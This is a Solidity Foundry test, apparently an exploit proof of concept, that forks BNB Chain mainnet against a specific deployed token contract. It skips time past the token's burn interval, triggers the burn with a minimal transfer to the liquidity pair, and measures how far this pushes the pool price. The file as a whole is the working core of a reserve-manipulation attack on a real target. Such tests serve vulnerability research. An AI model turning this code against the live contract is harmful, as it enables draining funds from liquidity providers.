// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IUniswapV2Pair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IUniswapV2Factory {
    function getPair(address, address) external view returns (address);
}

interface ISafeDefi {
    function lastBurnTime() external view returns (uint256);
    function burnInterval() external view returns (uint256);
}

contract SafeDefiPriceTest is Test {
    address constant TARGET  = 0xC87643eAD6591775BaF25E6cEDC7d292DD5046dd;
    address constant FACTORY = 0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73;
    address constant WBNB    = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;

    address pair;
    address tok0;

    function setUp() public {
        vm.createSelectFork("https://bsc-dataseed1.binance.org");
        pair = IUniswapV2Factory(FACTORY).getPair(TARGET, WBNB);
        tok0 = IUniswapV2Pair(pair).token0();
    }

    function _targetReserve() internal view returns (uint) {
        (uint112 r0, uint112 r1,) = IUniswapV2Pair(pair).getReserves();
        return tok0 == TARGET ? uint(r0) : uint(r1);
    }

    function _wbnbReserve() internal view returns (uint) {
        (uint112 r0, uint112 r1,) = IUniswapV2Pair(pair).getReserves();
        return tok0 == TARGET ? uint(r1) : uint(r0);
    }

    function testMeasureReserveManipulation() public {
        // Snapshot reserves BEFORE manipulation
        uint rBefore = _targetReserve();
        uint wBefore = _wbnbReserve();
        emit log_named_uint("SafeDefi reserve before", rBefore);
        emit log_named_uint("WBNB reserve before", wBefore);

        // Check burn timer
        uint lastBurn = ISafeDefi(TARGET).lastBurnTime();
        uint burnInt = ISafeDefi(TARGET).burnInterval();
        emit log_named_uint("lastBurnTime", lastBurn);
        emit log_named_uint("burnInterval", burnInt);
        emit log_named_uint("block.timestamp", block.timestamp);

        // If burn is not ready, warp past it
        if (block.timestamp < lastBurn + burnInt) {
            vm.warp(lastBurn + burnInt + 1);
            emit log_named_string("Warpt", "YES");
        }

        // Deal tokens and trigger the burn by transferring to pair
        uint oneGwei = 1e9; // minimal amount
        deal(TARGET, address(this), oneGwei);
        IERC20(TARGET).transfer(pair, oneGwei);

        // Measure reserves AFTER manipulation
        uint rAfter = _targetReserve();
        uint wAfter = _wbnbReserve();
        emit log_named_uint("SafeDefi reserve after", rAfter);
        emit log_named_uint("WBNB reserve after", wAfter);

        // Calculate price impact
        // Without manipulation: output = getAmountOut(oneGwei, rBefore, wBefore)
        // With manipulation:    output = getAmountOut(oneGwei, rAfter,  wAfter)
        uint normalOutput  = _getAmountOut(oneGwei, rBefore, wBefore);
        uint manipOutput   = _getAmountOut(oneGwei, rAfter,  wAfter);

        emit log_named_uint("Normal WBNB output  (1 gwei input)", normalOutput);
        emit log_named_uint("Manipulated WBNB output (1 gwei input)", manipOutput);

        if (manipOutput > normalOutput) {
            uint boost = (manipOutput - normalOutput) * 10000 / normalOutput;
            emit log_named_uint("Price boost (basis points)", boost);
            console.log("RESULT: RESERVE MANIPULATED");
        } else {
            console.log("RESULT: NO MANIPULATION");
        }
    }

    function _getAmountOut(uint amountIn, uint reserveIn, uint reserveOut) internal pure returns (uint) {
        uint amountInWithFee = amountIn * 997;
        uint numerator = amountInWithFee * reserveOut;
        uint denominator = reserveIn * 1000 + amountInWithFee;
        return numerator / denominator;
    }
}
